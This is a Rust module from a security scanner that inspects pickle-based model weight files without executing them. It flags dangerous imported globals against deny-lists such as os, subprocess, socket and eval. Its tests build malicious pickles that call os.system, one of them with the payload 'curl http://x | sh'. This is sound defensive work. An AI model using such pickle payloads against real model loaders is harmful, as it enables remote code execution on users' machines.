//! Pickle-based weights (`.bin`, `.pt`, `.pth`, `.pkl`, `.ckpt`, `.joblib`,
//! torch ZIP archives): never unpickled. A bounded opcode walker follows
//! protocols 0 to 5 with a model of the value stack just precise enough to
//! name every global the stream imports and whether it is called.

use std::collections::HashMap;
use std::fs::File;
use std::io::{self, BufReader, Read, Seek, SeekFrom};
use std::path::Path;

use super::ioc::{self, IocScanner};
use super::payload;
use super::report::{Finding, Severity};
use super::Options;

/// Most pickle bytes read from one stream.
const MAX_PICKLE_BYTES: u64 = 64 << 20;
const MAX_STACK: usize = 1_000_000;
const MAX_MEMO: usize = 1_000_000;
const MAX_LINE: usize = 4096;
const KEEP_STR: usize = 160;
const MAX_STRING_READ: u64 = 1 << 20;
const MAX_GLOBALS: usize = 512;
const MAX_PICKLES: usize = 8;
const LEGACY_TORCH_PICKLES: usize = 5;

/// A module and name the stream imports.
#[derive(Debug, Clone)]
pub struct Global {
    pub module: String,
    pub name: String,
    pub via: &'static str,
    /// Offset in the pickle stream of the import opcode.
    pub offset: u64,
    pub called: bool,
    pub args: Vec<String>,
}

#[derive(Debug, Default)]
pub struct Walk {
    pub globals: Vec<Global>,
    pub pickles: usize,
    pub bytes: u64,
    /// Why the first pickle could not be followed to its end.
    pub error: Option<String>,
    pub iocs: Vec<ioc::IocHit>,
}

#[derive(Clone, Debug)]
enum Item {
    Str(String),
    Mark,
    Global(usize),
    Tuple(Vec<String>),
    Other,
}

struct Cur<R> {
    r: R,
    buf: Vec<u8>,
    at: usize,
    filled: usize,
    pos: u64,
    iocs: IocScanner,
}

type Res<T> = Result<T, String>;

impl<R: Read> Cur<R> {
    fn new(r: R) -> Self {
        Cur {
            r,
            buf: vec![0; 64 * 1024],
            at: 0,
            filled: 0,
            pos: 0,
            iocs: IocScanner::new(0),
        }
    }

    fn fill(&mut self) -> Res<bool> {
        if self.at < self.filled {
            return Ok(true);
        }
        if self.pos >= MAX_PICKLE_BYTES {
            return Err(format!(
                "the stream is longer than the {MAX_PICKLE_BYTES} byte scan limit"
            ));
        }
        loop {
            match self.r.read(&mut self.buf) {
                Ok(0) => return Ok(false),
                Ok(n) => {
                    self.iocs.feed(&self.buf[..n]);
                    self.at = 0;
                    self.filled = n;
                    return Ok(true);
                }
                Err(e) if e.kind() == io::ErrorKind::Interrupted => {}
                Err(e) => return Err(format!("read error: {e}")),
            }
        }
    }

    fn byte(&mut self) -> Res<u8> {
        if !self.fill()? {
            return Err("the stream ends inside an opcode".into());
        }
        let b = self.buf[self.at];
        self.at += 1;
        self.pos += 1;
        Ok(b)
    }

    /// The next byte without consuming it; `None` at the end.
    fn peek(&mut self) -> Res<Option<u8>> {
        Ok(if self.fill()? {
            Some(self.buf[self.at])
        } else {
            None
        })
    }

    fn take(&mut self, n: u64, keep: bool) -> Res<Vec<u8>> {
        let mut out = Vec::new();
        let mut left = n;
        if self.pos.saturating_add(n) > MAX_PICKLE_BYTES + 1 {
            return Err(format!("an operand of {n} bytes runs past the scan limit"));
        }
        while left > 0 {
            if !self.fill()? {
                return Err("the stream ends inside an operand".into());
            }
            let k = ((self.filled - self.at) as u64).min(left) as usize;
            if keep {
                out.extend_from_slice(&self.buf[self.at..self.at + k]);
            }
            self.at += k;
            self.pos += k as u64;
            left -= k as u64;
        }
        Ok(out)
    }

    fn uint(&mut self, n: usize) -> Res<u64> {
        let b = self.take(n as u64, true)?;
        let mut full = [0u8; 8];
        full[..n].copy_from_slice(&b);
        Ok(u64::from_le_bytes(full))
    }

    fn line(&mut self) -> Res<Vec<u8>> {
        let mut out = Vec::new();
        loop {
            let b = self.byte()?;
            if b == b'\n' {
                return Ok(out);
            }
            if out.len() >= MAX_LINE {
                return Err("a text operand has no end".into());
            }
            out.push(b);
        }
    }
}

fn short(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes)
        .chars()
        .take(KEEP_STR)
        .collect()
}

struct Walker {
    stack: Vec<Item>,
    memo: HashMap<u64, Item>,
    next_memo: u64,
    globals: Vec<Global>,
}

impl Walker {
    fn push(&mut self, i: Item) -> Res<()> {
        if self.stack.len() >= MAX_STACK {
            return Err("the value stack grows past 1,000,000 items".into());
        }
        self.stack.push(i);
        Ok(())
    }

    fn pop(&mut self) -> Item {
        self.stack.pop().unwrap_or(Item::Other)
    }

    /// Pops down to and including the last mark; the items above it, in order.
    fn pop_mark(&mut self) -> Vec<Item> {
        match self.stack.iter().rposition(|i| matches!(i, Item::Mark)) {
            Some(p) => {
                let mut items = self.stack.split_off(p);
                items.remove(0);
                items
            }
            None => std::mem::take(&mut self.stack),
        }
    }

    fn global(&mut self, module: String, name: String, via: &'static str, offset: u64) -> usize {
        self.globals.push(Global {
            module,
            name,
            via,
            offset,
            called: false,
            args: Vec::new(),
        });
        self.globals.len() - 1
    }

    fn call(&mut self, callable: &Item, args: &Item) {
        if let Item::Global(i) = callable {
            if let Some(g) = self.globals.get_mut(*i) {
                g.called = true;
                if let Item::Tuple(a) = args {
                    g.args = a.clone();
                }
            }
        }
    }

    fn strings(items: &[Item]) -> Vec<String> {
        items
            .iter()
            .filter_map(|i| {
                if let Item::Str(s) = i {
                    Some(s.clone())
                } else {
                    None
                }
            })
            .take(6)
            .collect()
    }

    fn memo_put(&mut self, idx: u64) -> Res<()> {
        if self.memo.len() >= MAX_MEMO && !self.memo.contains_key(&idx) {
            return Err("the memo grows past 1,000,000 entries".into());
        }
        let top = self.stack.last().cloned().unwrap_or(Item::Other);
        self.memo.insert(idx, top);
        Ok(())
    }

    fn memo_get(&mut self, idx: u64) -> Res<()> {
        let v = self.memo.get(&idx).cloned().unwrap_or(Item::Other);
        self.push(v)
    }

    fn string_operand<R: Read>(c: &mut Cur<R>, len: u64) -> Res<Item> {
        if len > MAX_STRING_READ {
            c.take(len, false)?;
            return Ok(Item::Other);
        }
        Ok(Item::Str(short(&c.take(len, true)?)))
    }

    /// Runs one pickle to STOP.
    fn run<R: Read>(&mut self, c: &mut Cur<R>) -> Res<()> {
        loop {
            let op_at = c.pos;
            let op = c.byte()?;
            match op {
                b'.' => return Ok(()),
                b'(' => self.push(Item::Mark)?,
                b'0' => {
                    self.pop();
                }
                b'1' => {
                    self.pop_mark();
                }
                b'2' => {
                    let top = self.stack.last().cloned().unwrap_or(Item::Other);
                    self.push(top)?;
                }
                b'F' | b'I' | b'L' | b'P' => {
                    c.line()?;
                    self.push(Item::Other)?;
                }
                b'J' => {
                    c.take(4, false)?;
                    self.push(Item::Other)?;
                }
                b'K' => {
                    c.take(1, false)?;
                    self.push(Item::Other)?;
                }
                b'M' => {
                    c.take(2, false)?;
                    self.push(Item::Other)?;
                }
                b'G' => {
                    c.take(8, false)?;
                    self.push(Item::Other)?;
                }
                b'N' | 0x88 | 0x89 | b'}' | b']' | 0x8f | 0x97 => self.push(Item::Other)?,
                b'Q' => {
                    self.pop();
                    self.push(Item::Other)?;
                }
                b'R' => {
                    let args = self.pop();
                    let callable = self.pop();
                    self.call(&callable, &args);
                    self.push(Item::Other)?;
                }
                b'S' => {
                    let line = c.line()?;
                    let s = short(&line);
                    self.push(Item::Str(s.trim_matches(['\'', '"']).to_string()))?;
                }
                b'V' => {
                    let line = c.line()?;
                    self.push(Item::Str(short(&line)))?;
                }
                b'T' | b'X' | b'B' => {
                    let n = c.uint(4)?;
                    let item = if op == b'B' {
                        c.take(n, false)?;
                        Item::Other
                    } else {
                        Self::string_operand(c, n)?
                    };
                    self.push(item)?;
                }
                b'U' | b'C' | 0x8c => {
                    let n = c.uint(1)?;
                    let item = if op == b'C' {
                        c.take(n, false)?;
                        Item::Other
                    } else {
                        Self::string_operand(c, n)?
                    };
                    self.push(item)?;
                }
                0x8d | 0x8e | 0x96 => {
                    let n = c.uint(8)?;
                    let item = if op == 0x8d {
                        Self::string_operand(c, n)?
                    } else {
                        c.take(n, false)?;
                        Item::Other
                    };
                    self.push(item)?;
                }
                b'a' | b'b' => {
                    self.pop();
                }
                b'c' => {
                    let module = short(&c.line()?);
                    let name = short(&c.line()?);
                    let i = self.global(module, name, "GLOBAL", op_at);
                    self.push(Item::Global(i))?;
                }
                b'i' => {
                    let module = short(&c.line()?);
                    let name = short(&c.line()?);
                    let args = Self::strings(&self.pop_mark());
                    let i = self.global(module, name, "INST", op_at);
                    self.globals[i].called = true;
                    self.globals[i].args = args;
                    self.push(Item::Other)?;
                }
                0x93 => {
                    let name = self.pop();
                    let module = self.pop();
                    let (m, n) = match (module, name) {
                        (Item::Str(m), Item::Str(n)) => (m, n),
                        _ => ("<unresolved>".to_string(), "<unresolved>".to_string()),
                    };
                    let i = self.global(m, n, "STACK_GLOBAL", op_at);
                    self.push(Item::Global(i))?;
                }
                b'd' | b'l' | 0x91 => {
                    self.pop_mark();
                    self.push(Item::Other)?;
                }
                b'e' | b'u' | 0x90 => {
                    self.pop_mark();
                }
                b'o' => {
                    let items = self.pop_mark();
                    if let Some(first) = items.first() {
                        let args = Item::Tuple(Self::strings(&items[1..]));
                        self.call(&first.clone(), &args);
                    }
                    self.push(Item::Other)?;
                }
                b'g' => {
                    let line = c.line()?;
                    let idx = String::from_utf8_lossy(&line)
                        .trim()
                        .parse::<u64>()
                        .unwrap_or(u64::MAX);
                    self.memo_get(idx)?;
                }
                b'h' => {
                    let i = c.uint(1)?;
                    self.memo_get(i)?;
                }
                b'j' => {
                    let i = c.uint(4)?;
                    self.memo_get(i)?;
                }
                b'p' => {
                    let line = c.line()?;
                    let idx = String::from_utf8_lossy(&line)
                        .trim()
                        .parse::<u64>()
                        .unwrap_or(u64::MAX);
                    self.memo_put(idx)?;
                }
                b'q' => {
                    let i = c.uint(1)?;
                    self.memo_put(i)?;
                }
                b'r' => {
                    let i = c.uint(4)?;
                    self.memo_put(i)?;
                }
                0x94 => {
                    let idx = self.next_memo;
                    self.memo_put(idx)?;
                    self.next_memo += 1;
                }
                b's' => {
                    self.pop();
                    self.pop();
                }
                b't' => {
                    let items = self.pop_mark();
                    self.push(Item::Tuple(Self::strings(&items)))?;
                }
                b')' => self.push(Item::Tuple(Vec::new()))?,
                0x80 => {
                    c.take(1, false)?;
                }
                0x81 => {
                    let args = self.pop();
                    let cls = self.pop();
                    self.call(&cls, &args);
                    self.push(Item::Other)?;
                }
                0x92 => {
                    self.pop();
                    let args = self.pop();
                    let cls = self.pop();
                    self.call(&cls, &args);
                    self.push(Item::Other)?;
                }
                0x82 => {
                    c.take(1, false)?;
                    self.push(Item::Other)?;
                }
                0x83 => {
                    c.take(2, false)?;
                    self.push(Item::Other)?;
                }
                0x84 => {
                    c.take(4, false)?;
                    self.push(Item::Other)?;
                }
                0x85..=0x87 => {
                    let n = (op - 0x84) as usize;
                    let mut strings = Vec::new();
                    for _ in 0..n {
                        if let Item::Str(s) = self.pop() {
                            strings.push(s);
                        }
                    }
                    strings.reverse();
                    self.push(Item::Tuple(strings))?;
                }
                0x8a => {
                    let n = c.uint(1)?;
                    c.take(n, false)?;
                    self.push(Item::Other)?;
                }
                0x8b => {
                    let n = c.uint(4)?;
                    c.take(n, false)?;
                    self.push(Item::Other)?;
                }
                0x95 => {
                    c.take(8, false)?;
                }
                0x98 => {}
                other => return Err(format!("unknown opcode 0x{other:02x} at byte {op_at}")),
            }
        }
    }
}

/// Walks the pickle(s) in `reader`.
pub fn walk<R: Read>(reader: R) -> Walk {
    let mut c = Cur::new(reader);
    let mut out = Walk::default();
    let legacy_torch = {
        // b"\x80\x02\x8a\x0a" + torch's magic number.
        c.fill().ok();
        c.buf[c.at..c.filled]
            .starts_with(b"\x80\x02\x8a\x0a\x6c\xfc\x9c\x46\xf9\x20\x6a\xa8\x50\x19")
    };
    let limit = if legacy_torch {
        LEGACY_TORCH_PICKLES
    } else {
        MAX_PICKLES
    };
    for index in 0..limit {
        let mut w = Walker {
            stack: Vec::new(),
            memo: HashMap::new(),
            next_memo: 0,
            globals: Vec::new(),
        };
        let result = w.run(&mut c);
        match result {
            Ok(()) => {
                out.pickles += 1;
                for g in w.globals {
                    if out.globals.len() < MAX_GLOBALS {
                        out.globals.push(g);
                    }
                }
            }
            Err(e) => {
                if index == 0 {
                    out.error = Some(e);
                    for g in w.globals {
                        if out.globals.len() < MAX_GLOBALS {
                            out.globals.push(g);
                        }
                    }
                }
                break;
            }
        }
        match c.peek() {
            Ok(Some(_)) => {}
            _ => break,
        }
    }
    out.bytes = c.pos;
    out.iocs = std::mem::take(&mut c.iocs.hits);
    out
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Verdict {
    Safe,
    Unknown,
    Dangerous,
}

/// Modules whose import in a model file means code execution or I/O.
const DANGEROUS_MODULES: &[&str] = &[
    "os",
    "posix",
    "nt",
    "subprocess",
    "sys",
    "socket",
    "shutil",
    "pty",
    "importlib",
    "runpy",
    "webbrowser",
    "ctypes",
    "requests",
    "urllib",
    "urllib2",
    "base64",
    "marshal",
    "pickle",
    "_pickle",
    "cPickle",
    "commands",
    "popen2",
    "multiprocessing",
    "http",
    "httplib",
    "ftplib",
    "telnetlib",
    "smtplib",
    "code",
    "codeop",
    "pdb",
    "timeit",
    "zipimport",
    "pip",
    "setuptools",
    "distutils",
    "platform",
    "tempfile",
    "glob",
    "pathlib",
];

const DANGEROUS_BUILTINS: &[&str] = &[
    "eval",
    "exec",
    "compile",
    "open",
    "__import__",
    "getattr",
    "setattr",
    "delattr",
    "globals",
    "locals",
    "vars",
    "input",
    "breakpoint",
    "execfile",
    "reload",
    "memoryview",
];

const SAFE_BUILTINS: &[&str] = &[
    "set",
    "frozenset",
    "list",
    "dict",
    "tuple",
    "bytearray",
    "bytes",
    "int",
    "float",
    "complex",
    "bool",
    "str",
    "slice",
    "range",
    "object",
];

const TORCH_UTILS: &[&str] = &[
    "_rebuild_tensor",
    "_rebuild_tensor_v2",
    "_rebuild_tensor_v3",
    "_rebuild_parameter",
    "_rebuild_parameter_with_state",
    "_rebuild_qtensor",
    "_rebuild_meta_tensor_no_storage",
    "_rebuild_device_tensor_from_numpy",
];

const TORCH_DTYPES: &[&str] = &[
    "float16",
    "float32",
    "float64",
    "bfloat16",
    "half",
    "float",
    "double",
    "int8",
    "int16",
    "int32",
    "int64",
    "uint8",
    "bool",
    "complex64",
    "complex128",
    "Size",
    "device",
    "dtype",
    "per_tensor_affine",
    "per_channel_affine",
    "per_tensor_symmetric",
    "per_channel_symmetric",
    "per_channel_affine_float_qparams",
    "qint8",
    "quint8",
    "qint32",
    "quint4x2",
    "quint2x4",
];

/// `torch.jit._pickle`'s helpers, which TorchScript archives call.
const TORCH_JIT_PICKLE: &[&str] = &[
    "build_intlist",
    "build_tensorlist",
    "build_doublelist",
    "build_boollist",
    "build_tensor_from_id",
    "restore_type_tag",
];

pub fn classify(module: &str, name: &str) -> Verdict {
    let module = match module {
        "__builtin__" => "builtins",
        "copy_reg" => "copyreg",
        m => m,
    };
    if module == "builtins" {
        return if DANGEROUS_BUILTINS.contains(&name) {
            Verdict::Dangerous
        } else if SAFE_BUILTINS.contains(&name) {
            Verdict::Safe
        } else {
            Verdict::Unknown
        };
    }
    let top = module.split('.').next().unwrap_or(module);
    if DANGEROUS_MODULES.contains(&top) {
        return Verdict::Dangerous;
    }
    let safe = match module {
        "torch._utils" => TORCH_UTILS.contains(&name),
        "torch" => name.ends_with("Storage") || TORCH_DTYPES.contains(&name),
        "torch.jit._pickle" => TORCH_JIT_PICKLE.contains(&name),
        // TorchScript classes: resolved by torch's own unpickler, not imported.
        m if m == "__torch__" || m.starts_with("__torch__.") => true,
        "torch.storage" => matches!(name, "UntypedStorage" | "TypedStorage"),
        "torch.nn.parameter" => matches!(name, "Parameter" | "Buffer"),
        "collections" => matches!(name, "OrderedDict" | "defaultdict" | "Counter" | "deque"),
        "copyreg" => name == "_reconstructor",
        "_codecs" => name == "encode",
        "numpy" => matches!(name, "ndarray" | "dtype") || is_numpy_scalar(name),
        "numpy.core.multiarray" | "numpy._core.multiarray" => {
            matches!(name, "_reconstruct" | "scalar")
        }
        "numpy.core.numeric" | "numpy._core.numeric" => name == "_frombuffer",
        "numpy.dtypes" => name.ends_with("DType"),
        _ => false,
    };
    if safe {
        Verdict::Safe
    } else {
        Verdict::Unknown
    }
}

fn is_numpy_scalar(name: &str) -> bool {
    matches!(
        name,
        "float16"
            | "float32"
            | "float64"
            | "int8"
            | "int16"
            | "int32"
            | "int64"
            | "uint8"
            | "uint16"
            | "uint32"
            | "uint64"
            | "bool_"
            | "complex64"
            | "complex128"
            | "intc"
            | "longlong"
            | "ulonglong"
    )
}

/// Findings for one walked pickle stream. `what` says which stream, `base`
/// is the stream's offset in its file when it is the file itself.
fn findings(walk: &Walk, what: &str, base: Option<u64>, out: &mut Vec<Finding>) {
    let mut seen: Vec<(String, String)> = Vec::new();
    let mut unknown: Vec<String> = Vec::new();
    let mut first_unknown: Option<u64> = None;
    for g in &walk.globals {
        let key = (g.module.clone(), g.name.clone());
        match classify(&g.module, &g.name) {
            Verdict::Safe => {}
            Verdict::Dangerous => {
                if seen.contains(&key) || seen.len() >= 16 {
                    continue;
                }
                seen.push(key);
                let called = if g.called {
                    " and the stream calls it"
                } else {
                    ""
                };
                let args = if g.args.is_empty() {
                    String::new()
                } else {
                    format!(" with {:?}", g.args)
                };
                let mut f = Finding::new(
                    "LLMMAN-PICKLE-DANGEROUS-GLOBAL",
                    Severity::Critical,
                    format!("Pickle imports {}.{}", g.module, g.name),
                    format!(
                        "{what} imports {}.{} via {}{called}{args}. Loading it with pickle.load or torch.load runs this code.",
                        g.module, g.name, g.via
                    ),
                )
                .with_evidence(format!("{}.{}{}", g.module, g.name, args).as_bytes());
                if let Some(b) = base {
                    f = f.at_offset(b + g.offset);
                }
                out.push(f);
            }
            Verdict::Unknown => {
                let label = format!("{}.{}", g.module, g.name);
                if !unknown.contains(&label) && unknown.len() < 64 {
                    unknown.push(label);
                    first_unknown.get_or_insert(g.offset);
                }
            }
        }
    }
    if !unknown.is_empty() {
        let shown: Vec<&str> = unknown.iter().take(12).map(String::as_str).collect();
        let mut f = Finding::new(
            "LLMMAN-PICKLE-UNKNOWN-GLOBAL",
            Severity::High,
            "Pickle imports code outside the tensor allow-list",
            format!(
                "{what} imports {} global(s) that are not torch, numpy or collections tensor internals: {}{}. Unpickling imports and may call each of them.",
                unknown.len(),
                shown.join(", "),
                if unknown.len() > shown.len() { ", ..." } else { "" }
            ),
        )
        .with_evidence(shown[0].as_bytes());
        if let (Some(b), Some(o)) = (base, first_unknown) {
            f = f.at_offset(b + o);
        }
        out.push(f);
    }
    if let Some(f) = ioc::finding_for(&walk.iocs, what, base) {
        out.push(f);
    }
}

pub const PICKLE_EXTENSIONS: &[&str] = &["bin", "pt", "pth", "pkl", "pickle", "ckpt", "joblib"];

pub fn has_pickle_extension(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| PICKLE_EXTENSIONS.contains(&e.to_ascii_lowercase().as_str()))
}

/// Most a `data.pkl` member of a torch archive may inflate to.
const MAX_MEMBER: u64 = MAX_PICKLE_BYTES;

/// Scans a pickle-format file. `by_extension` says the name alone marks it as
/// pickle (so its mere presence is a finding even if the content is not).
pub fn scan(
    path: &Path,
    file_len: u64,
    _opts: &Options,
    by_extension: bool,
) -> io::Result<Vec<Finding>> {
    let mut out = Vec::new();
    let mut file = File::open(path)?;
    let head = super::read_at(&mut file, 0, 4)?;
    if head.starts_with(b"PK\x03\x04") {
        let reader = BufReader::new(File::open(path)?);
        match zip::ZipArchive::new(reader) {
            Ok(mut archive) => {
                let names: Vec<String> = (0..archive.len().min(100_000))
                    .filter_map(|i| archive.name_for_index(i)?.ok().map(|n| n.into_owned()))
                    .collect();
                let pickles: Vec<usize> = (0..names.len())
                    .filter(|&i| names[i].ends_with(".pkl"))
                    .collect();
                let torch = names.iter().any(|n| n.ends_with("data.pkl"));
                if torch || by_extension {
                    out.push(format_finding(path, torch, true));
                }
                let exe: Vec<&String> = names
                    .iter()
                    .filter(|n| {
                        payload::is_code_member(n) && !n.ends_with(".py") && !n.ends_with(".pyc")
                    })
                    .collect();
                if !exe.is_empty() {
                    out.push(
                        Finding::new(
                            "LLMMAN-EXECUTABLE-IN-MODEL",
                            Severity::Critical,
                            "Executable inside a model archive",
                            format!(
                                "The archive holds native or script members: {}.",
                                exe.iter()
                                    .take(8)
                                    .map(|s| s.as_str())
                                    .collect::<Vec<_>>()
                                    .join(", ")
                            ),
                        )
                        .with_evidence(exe[0].as_bytes()),
                    );
                }
                for i in pickles {
                    let name = names[i].clone();
                    match archive.by_index(i) {
                        Ok(entry) => {
                            if entry.size() > MAX_MEMBER {
                                out.push(Finding::new(
                                    "LLMMAN-PICKLE-MALFORMED",
                                    Severity::Medium,
                                    "Pickle member too large to inspect",
                                    format!("{name} inflates to {} bytes, above the {MAX_MEMBER} byte limit; only its first {MAX_MEMBER} bytes were inspected.", entry.size()),
                                ));
                            }
                            let w = walk(entry.take(MAX_MEMBER));
                            let what = format!("Pickle member {name}");
                            malformed(&w, &what, &mut out);
                            findings(&w, &what, None, &mut out);
                        }
                        Err(e) => out.push(Finding::new(
                            "LLMMAN-PICKLE-MALFORMED",
                            Severity::Medium,
                            "Pickle member cannot be read",
                            format!("{name}: {e}"),
                        )),
                    }
                }
            }
            Err(e) => {
                if by_extension {
                    out.push(format_finding(path, false, false));
                }
                out.push(Finding::new(
                    "LLMMAN-PICKLE-MALFORMED",
                    Severity::Medium,
                    "Archive cannot be opened",
                    format!(
                        "The file starts like a ZIP but its central directory is unreadable: {e}."
                    ),
                ));
            }
        }
        return Ok(out);
    }
    if by_extension {
        out.push(format_finding(path, false, false));
    }
    file.seek(SeekFrom::Start(0))?;
    let w = walk(BufReader::new(file));
    let first = head.first().copied();
    if w.error.is_some() && first == Some(0x80) {
        malformed(&w, "The pickle stream", &mut out);
    }
    if w.pickles > 0 || first == Some(0x80) {
        findings(&w, "The pickle stream", Some(0), &mut out);
    }
    let _ = file_len;
    Ok(out)
}

fn malformed(w: &Walk, what: &str, out: &mut Vec<Finding>) {
    if let Some(e) = &w.error {
        out.push(Finding::new(
            "LLMMAN-PICKLE-MALFORMED",
            Severity::Medium,
            "Pickle stream cannot be followed to its end",
            format!("{what} stops making sense: {e}. Globals seen before that point were still checked."),
        ));
    }
}

fn format_finding(path: &Path, torch: bool, zip: bool) -> Finding {
    let kind = if torch {
        "a PyTorch archive (a ZIP holding data.pkl)"
    } else if zip {
        "a ZIP archive"
    } else {
        "a pickle-format file"
    };
    Finding::new(
        "LLMMAN-PICKLE-FORMAT",
        Severity::Medium,
        "Pickle-based weights",
        format!(
            "{} is {kind}. Pickle can execute arbitrary code when loaded; safetensors or GGUF cannot. The opcode stream was inspected without executing it.",
            path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default()
        ),
    )
}

#[cfg(test)]
pub(crate) mod testutil {
    /// `GLOBAL module name`, `BINUNICODE arg`, `TUPLE1`, `REDUCE`, `STOP`.
    pub fn reduce_pickle(module: &str, name: &str, arg: &str) -> Vec<u8> {
        let mut p = vec![0x80, 2];
        p.extend_from_slice(format!("c{module}\n{name}\n").as_bytes());
        p.push(b'X');
        p.extend_from_slice(&(arg.len() as u32).to_le_bytes());
        p.extend_from_slice(arg.as_bytes());
        p.extend_from_slice(&[0x85, b'R', b'.']);
        p
    }

    /// A protocol 4 pickle importing through STACK_GLOBAL with memoized strings.
    pub fn stack_global_pickle(module: &str, name: &str, arg: &str) -> Vec<u8> {
        let mut p = vec![0x80, 4];
        for s in [module, name] {
            p.push(0x8c);
            p.push(s.len() as u8);
            p.extend_from_slice(s.as_bytes());
            p.push(0x94);
        }
        p.extend_from_slice(&[0x93, 0x94, 0x8c, arg.len() as u8]);
        p.extend_from_slice(arg.as_bytes());
        p.extend_from_slice(&[0x94, 0x85, 0x94, b'R', 0x94, b'.']);
        p
    }

    /// What `torch.save` writes for a state dict: only tensor internals.
    pub fn torch_state_dict_pickle() -> Vec<u8> {
        let mut p = vec![0x80, 2];
        p.extend_from_slice(b"ccollections\nOrderedDict\nq\x00)Rq\x01(X\x01\x00\x00\x00wq\x02");
        p.extend_from_slice(b"ctorch._utils\n_rebuild_tensor_v2\nq\x03(");
        p.extend_from_slice(b"(X\x07\x00\x00\x00storageq\x04ctorch\nFloatStorage\nq\x05X\x01\x00\x00\x000q\x06X\x03\x00\x00\x00cpuq\x07K\x04tq\x08Qq\t");
        p.extend_from_slice(b"K\x00K\x02K\x02\x86q\nK\x02K\x01\x86q\x0b\x89ccollections\nOrderedDict\nq\x0c)Rq\rtq\x0eRq\x0fusb.");
        p
    }
}

#[cfg(test)]
mod tests {
    use super::testutil::*;
    use super::*;

    fn globals_of(p: &[u8]) -> Vec<(String, String, bool)> {
        walk(p)
            .globals
            .into_iter()
            .map(|g| (g.module, g.name, g.called))
            .collect()
    }

    #[test]
    fn walker_names_the_global_and_the_call() {
        let g = globals_of(&reduce_pickle("os", "system", "echo hi"));
        assert_eq!(g, [("os".to_string(), "system".to_string(), true)]);
        let w = walk(&reduce_pickle("posix", "system", "id")[..]);
        assert_eq!(w.globals[0].args, ["id"]);
        assert_eq!(w.pickles, 1);
        assert!(w.error.is_none());
    }

    #[test]
    fn stack_global_with_memoized_strings_is_resolved() {
        let g = globals_of(&stack_global_pickle("subprocess", "Popen", "id"));
        assert_eq!(g, [("subprocess".to_string(), "Popen".to_string(), true)]);
    }

    #[test]
    fn protocol_zero_inst_and_obj_are_followed() {
        let inst = b"(S'id'\nios\nsystem\n.";
        let w = walk(&inst[..]);
        assert_eq!(w.globals[0].module, "os");
        assert!(w.globals[0].called);
        let obj = b"(cos\nsystem\nS'id'\no.";
        let w = walk(&obj[..]);
        assert!(w.globals[0].called, "{:?}", w.globals);
    }

    #[test]
    fn classification_follows_the_allow_and_deny_lists() {
        for (m, n) in [
            ("os", "system"),
            ("subprocess", "Popen"),
            ("builtins", "eval"),
            ("__builtin__", "exec"),
            ("posix", "system"),
            ("socket", "socket"),
            ("os.path", "join"),
            ("pickle", "loads"),
            ("importlib", "import_module"),
            ("ctypes", "CDLL"),
            ("urllib.request", "urlopen"),
            ("base64", "b64decode"),
            ("marshal", "loads"),
            ("shutil", "rmtree"),
            ("sys", "exit"),
            ("pty", "spawn"),
            ("runpy", "run_path"),
            ("webbrowser", "open"),
            ("requests", "get"),
            ("nt", "system"),
        ] {
            assert_eq!(classify(m, n), Verdict::Dangerous, "{m}.{n}");
        }
        for (m, n) in [
            ("torch._utils", "_rebuild_tensor_v2"),
            ("torch", "FloatStorage"),
            ("torch", "BFloat16Storage"),
            ("collections", "OrderedDict"),
            ("numpy.core.multiarray", "_reconstruct"),
            ("numpy", "dtype"),
            ("numpy", "ndarray"),
            ("torch", "per_tensor_affine"),
            ("torch", "qint8"),
            ("torch.jit._pickle", "build_intlist"),
            ("__torch__", "MyModule"),
            ("__torch__.torch.nn.modules.container", "Sequential"),
            ("_codecs", "encode"),
            ("builtins", "set"),
            ("torch.nn.parameter", "Parameter"),
        ] {
            assert_eq!(classify(m, n), Verdict::Safe, "{m}.{n}");
        }
        for (m, n) in [
            ("sklearn.tree", "DecisionTree"),
            ("torch", "load"),
            ("torch.storage", "_load_from_bytes"),
            ("transformers.x", "Y"),
            ("builtins", "type"),
        ] {
            assert_eq!(classify(m, n), Verdict::Unknown, "{m}.{n}");
        }
    }

    #[test]
    fn benign_torch_state_dict_has_no_dangerous_or_unknown_globals() {
        let w = walk(&torch_state_dict_pickle()[..]);
        assert!(w.error.is_none(), "{:?}", w.error);
        let mut out = Vec::new();
        findings(&w, "test", Some(0), &mut out);
        assert!(out.is_empty(), "{out:#?}");
        assert!(w.globals.len() >= 3);
    }

    fn scan_file(name: &str, bytes: &[u8]) -> Vec<Finding> {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join(name);
        std::fs::write(&p, bytes).unwrap();
        scan(
            &p,
            bytes.len() as u64,
            &Options::default(),
            has_pickle_extension(&p),
        )
        .unwrap()
    }

    fn ids(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.id.as_str()).collect()
    }

    #[test]
    fn os_system_reduce_is_critical_and_presence_is_medium() {
        let f = scan_file(
            "model.bin",
            &reduce_pickle("posix", "system", "curl http://x | sh"),
        );
        assert!(f
            .iter()
            .any(|f| f.id == "LLMMAN-PICKLE-FORMAT" && f.severity == Severity::Medium));
        let d = f
            .iter()
            .find(|f| f.id == "LLMMAN-PICKLE-DANGEROUS-GLOBAL")
            .expect("dangerous");
        assert_eq!(d.severity, Severity::Critical);
        assert!(d.evidence.as_ref().unwrap().contains("curl"));
        let f = scan_file("model.pkl", &stack_global_pickle("builtins", "eval", "1+1"));
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
    }

    #[test]
    fn unknown_global_is_high() {
        let f = scan_file("m.joblib", &reduce_pickle("sklearn.tree", "Tree", "x"));
        assert!(f
            .iter()
            .any(|f| f.id == "LLMMAN-PICKLE-UNKNOWN-GLOBAL" && f.severity == Severity::High));
    }

    #[test]
    fn torch_zip_archive_is_inspected_through_data_pkl() {
        let benign = payload::testutil::zip_with("archive/data.pkl", &torch_state_dict_pickle());
        let f = scan_file("model.pt", &benign);
        assert_eq!(ids(&f), ["LLMMAN-PICKLE-FORMAT"], "{f:#?}");
        let evil =
            payload::testutil::zip_with("archive/data.pkl", &reduce_pickle("os", "system", "id"));
        let f = scan_file("model.bin", &evil);
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
        // No extension, but a data.pkl member still marks it.
        let f = scan_file("weights", &evil);
        assert!(
            ids(&f).contains(&"LLMMAN-PICKLE-FORMAT")
                && ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL")
        );
    }

